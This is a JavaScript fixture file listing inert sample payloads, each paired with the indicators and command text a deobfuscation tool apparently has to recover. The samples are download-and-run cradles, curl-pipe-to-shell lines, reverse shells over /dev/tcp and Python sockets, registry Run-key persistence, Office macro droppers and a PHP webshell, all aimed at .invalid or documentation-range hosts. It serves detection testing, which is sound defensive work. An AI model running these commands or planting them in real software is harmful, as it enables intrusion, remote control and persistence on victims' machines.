'use strict';
// payloads.js — the scripts the deobfuscation-depth measure hides and then
// asks Loupe to find again (scripts/misc/deobf_depth.js).
//
// Every payload is inert: its hosts are on the reserved `.invalid` domain or
// in the documentation ranges (192.0.2.0/24, 198.51.100.0/24,
// 203.0.113.0/24), and nothing here is ever run. Each one names what has to
// come back for the sample to count as "got back":
//
//   iocs      indicators, matched as written (case-insensitive);
//   commands  the recognisable command text, matched case-insensitively
//             with runs of white space read as one space.
//
// A payload is small on purpose: the measure is about how deep the
// decoders reach, not how they cope with size.

const PAYLOADS = [
  // ── PowerShell ─────────────────────────────────────────────────────────
  {
    lang: 'ps', name: 'cradle',
    text: "IEX (New-Object Net.WebClient).DownloadString('http://update.example.invalid/stage2.ps1')",
    iocs: ['http://update.example.invalid/stage2.ps1'],
    commands: ['Net.WebClient', 'DownloadString'],
  },
  {
    lang: 'ps', name: 'iwr-run',
    text: "Invoke-WebRequest -Uri 'https://cdn.example.invalid/tool.exe' -OutFile \"$env:TEMP\\tool.exe\"; Start-Process \"$env:TEMP\\tool.exe\"",
    iocs: ['https://cdn.example.invalid/tool.exe'],
    commands: ['Invoke-WebRequest', 'Start-Process'],
  },
  {
    lang: 'ps', name: 'runkey',
    text: "Set-ItemProperty -Path 'HKCU:\\Software\\Microsoft\\Windows\\CurrentVersion\\Run' -Name 'Updater' -Value 'mshta http://198.51.100.7/u.hta'",
    iocs: ['http://198.51.100.7/u.hta'],
    commands: ['Set-ItemProperty', 'CurrentVersion\\Run'],
  },

  // ── cmd.exe ────────────────────────────────────────────────────────────
  {
    lang: 'cmd', name: 'certutil',
    text: 'certutil -urlcache -split -f http://files.example.invalid/a.exe %TEMP%\\a.exe',
    iocs: ['http://files.example.invalid/a.exe'],
    commands: ['certutil -urlcache -split -f'],
  },
  {
    lang: 'cmd', name: 'ps-launch',
    text: 'powershell -nop -w hidden -c iwr https://cdn.example.invalid/p.ps1 -OutFile %TEMP%\\p.ps1',
    iocs: ['https://cdn.example.invalid/p.ps1'],
    commands: ['powershell -nop -w hidden'],
  },
  {
    lang: 'cmd', name: 'bitsadmin',
    text: 'bitsadmin /transfer job /download /priority high http://192.0.2.15/b.exe %APPDATA%\\b.exe',
    iocs: ['http://192.0.2.15/b.exe'],
    commands: ['bitsadmin /transfer'],
  },

  // ── Bash ───────────────────────────────────────────────────────────────
  {
    lang: 'bash', name: 'curl-sh',
    text: 'curl -fsSL https://get.example.invalid/install.sh | sh',
    iocs: ['https://get.example.invalid/install.sh'],
    commands: ['curl -fsSL'],
  },
  {
    lang: 'bash', name: 'wget-run',
    text: 'wget -qO /tmp/.x http://198.51.100.20/x && chmod +x /tmp/.x && /tmp/.x',
    iocs: ['http://198.51.100.20/x'],
    commands: ['wget -qO', 'chmod +x'],
  },
  {
    lang: 'bash', name: 'devtcp',
    text: 'bash -i >& /dev/tcp/192.0.2.44/4444 0>&1',
    iocs: ['192.0.2.44'],
    commands: ['/dev/tcp/192.0.2.44/4444'],
  },

  // ── JavaScript (browser / Node) ────────────────────────────────────────
  {
    lang: 'js', name: 'fetch',
    text: "fetch('https://beacon.example.invalid/c?id=' + navigator.userAgent).then(function (r) { return r.text(); }).then(function (t) { document.body.innerHTML = t; });",
    iocs: ['https://beacon.example.invalid/c?id='],
    commands: ['navigator.userAgent', 'innerHTML'],
  },
  {
    lang: 'js', name: 'child-process',
    text: "require('child_process').exec('curl -s https://pkg.example.invalid/p.sh | sh');",
    iocs: ['https://pkg.example.invalid/p.sh'],
    commands: ['child_process', 'curl -s'],
  },
  {
    lang: 'js', name: 'redirect',
    text: "window.location.href = 'https://login.example.invalid/verify?session=1';",
    iocs: ['https://login.example.invalid/verify?session=1'],
    commands: ['location.href'],
  },

  // ── JScript for Windows Script Host ────────────────────────────────────
  {
    lang: 'jscript', name: 'run',
    text: 'var sh = new ActiveXObject("WScript.Shell");\nsh.Run("powershell -nop -w hidden -c iwr https://dl.example.invalid/s.ps1 | iex", 0);',
    iocs: ['https://dl.example.invalid/s.ps1'],
    commands: ['WScript.Shell', 'powershell -nop -w hidden'],
  },
  {
    lang: 'jscript', name: 'xmlhttp',
    text: 'var x = new ActiveXObject("MSXML2.XMLHTTP");\nx.open("GET", "http://files.example.invalid/a.exe", false);\nx.send();\nvar s = new ActiveXObject("ADODB.Stream");\ns.Type = 1;\ns.Open();\ns.Write(x.responseBody);\ns.SaveToFile("C:\\\\Users\\\\Public\\\\a.exe", 2);',
    iocs: ['http://files.example.invalid/a.exe'],
    commands: ['MSXML2.XMLHTTP', 'ADODB.Stream'],
  },
  {
    lang: 'jscript', name: 'exec',
    text: 'WScript.CreateObject("WScript.Shell").Exec("cmd /c certutil -urlcache -f http://192.0.2.31/c.exe c.exe");',
    iocs: ['http://192.0.2.31/c.exe'],
    commands: ['certutil -urlcache -f'],
  },

  // ── VBScript ───────────────────────────────────────────────────────────
  {
    lang: 'vbs', name: 'run',
    text: 'Set sh = CreateObject("WScript.Shell")\nsh.Run "powershell -nop -w hidden -c iwr https://dl.example.invalid/s.ps1 | iex", 0, False',
    iocs: ['https://dl.example.invalid/s.ps1'],
    commands: ['WScript.Shell', 'powershell -nop -w hidden'],
  },
  {
    lang: 'vbs', name: 'xmlhttp',
    text: 'Set x = CreateObject("MSXML2.XMLHTTP")\nx.Open "GET", "http://files.example.invalid/a.exe", False\nx.Send\nSet s = CreateObject("ADODB.Stream")\ns.Type = 1\ns.Open\ns.Write x.ResponseBody\ns.SaveToFile "C:\\Users\\Public\\a.exe", 2',
    iocs: ['http://files.example.invalid/a.exe'],
    commands: ['MSXML2.XMLHTTP', 'ADODB.Stream'],
  },
  {
    lang: 'vbs', name: 'runkey',
    text: 'Set sh = CreateObject("WScript.Shell")\nsh.RegWrite "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\Upd", "mshta http://198.51.100.9/u.hta", "REG_SZ"',
    iocs: ['http://198.51.100.9/u.hta'],
    commands: ['CurrentVersion\\Run', 'mshta'],
  },

  // ── VBA (Office macros) ────────────────────────────────────────────────
  {
    lang: 'vba', name: 'shell',
    text: 'Sub AutoOpen()\n    Shell "powershell -nop -w hidden -c iwr https://dl.example.invalid/m.ps1 | iex", vbHide\nEnd Sub',
    iocs: ['https://dl.example.invalid/m.ps1'],
    commands: ['powershell -nop -w hidden'],
  },
  {
    lang: 'vba', name: 'xmlhttp',
    text: 'Sub Document_Open()\n    Dim x, s\n    Set x = CreateObject("MSXML2.XMLHTTP")\n    x.Open "GET", "http://files.example.invalid/d.exe", False\n    x.Send\n    Set s = CreateObject("ADODB.Stream")\n    s.Type = 1\n    s.Open\n    s.Write x.ResponseBody\n    s.SaveToFile Environ("TEMP") & "\\d.exe", 2\nEnd Sub',
    iocs: ['http://files.example.invalid/d.exe'],
    commands: ['MSXML2.XMLHTTP', 'ADODB.Stream'],
  },
  {
    lang: 'vba', name: 'wmi',
    text: 'Sub Workbook_Open()\n    Dim pid\n    GetObject("winmgmts:\\\\.\\root\\cimv2:Win32_Process").Create "mshta http://198.51.100.12/x.hta", Null, Null, pid\nEnd Sub',
    iocs: ['http://198.51.100.12/x.hta'],
    commands: ['Win32_Process', 'mshta'],
  },

  // ── Python ─────────────────────────────────────────────────────────────
  {
    lang: 'py', name: 'os-system',
    text: "import os\nos.system('curl -s https://py.example.invalid/p.sh | sh')",
    iocs: ['https://py.example.invalid/p.sh'],
    commands: ['os.system', 'curl -s'],
  },
  {
    lang: 'py', name: 'urlopen-exec',
    text: "import urllib.request\nexec(urllib.request.urlopen('https://py.example.invalid/stage.py').read())",
    iocs: ['https://py.example.invalid/stage.py'],
    commands: ['urllib.request.urlopen'],
  },
  {
    lang: 'py', name: 'socket',
    text: "import socket, subprocess\ns = socket.create_connection(('192.0.2.77', 443))\nsubprocess.call(['/bin/sh', '-i'], stdin=s.fileno(), stdout=s.fileno())",
    iocs: ['192.0.2.77'],
    commands: ['socket.create_connection', 'subprocess.call'],
  },

  // ── PHP ────────────────────────────────────────────────────────────────
  {
    lang: 'php', name: 'system',
    text: "system('wget -qO- http://php.example.invalid/x.sh | sh');",
    iocs: ['http://php.example.invalid/x.sh'],
    commands: ['wget -qO-'],
  },
  {
    lang: 'php', name: 'dropper',
    text: "file_put_contents('/tmp/x.php', file_get_contents('https://php.example.invalid/shell.txt'));",
    iocs: ['https://php.example.invalid/shell.txt'],
    commands: ['file_put_contents', 'file_get_contents'],
  },
  {
    lang: 'php', name: 'webshell',
    text: "if (isset($_GET['c'])) { echo shell_exec($_GET['c']); }",
    iocs: [],
    commands: ["shell_exec($_GET['c'])"],
  },

  // ── AppleScript ────────────────────────────────────────────────────────
  {
    lang: 'applescript', name: 'curl-sh',
    text: 'do shell script "curl -s https://mac.example.invalid/a.sh | sh"',
    iocs: ['https://mac.example.invalid/a.sh'],
    commands: ['curl -s'],
  },
  {
    lang: 'applescript', name: 'drop-run',
    text: 'do shell script "curl -o /tmp/u http://198.51.100.30/u && chmod +x /tmp/u && /tmp/u"',
    iocs: ['http://198.51.100.30/u'],
    commands: ['curl -o /tmp/u', 'chmod +x'],
  },
  {
    lang: 'applescript', name: 'agent',
    text: 'do shell script "curl -s https://mac.example.invalid/agent -o ~/Library/.agent && ~/Library/.agent &"',
    iocs: ['https://mac.example.invalid/agent'],
    commands: ['~/Library/.agent'],
  },
];

module.exports = { PAYLOADS };
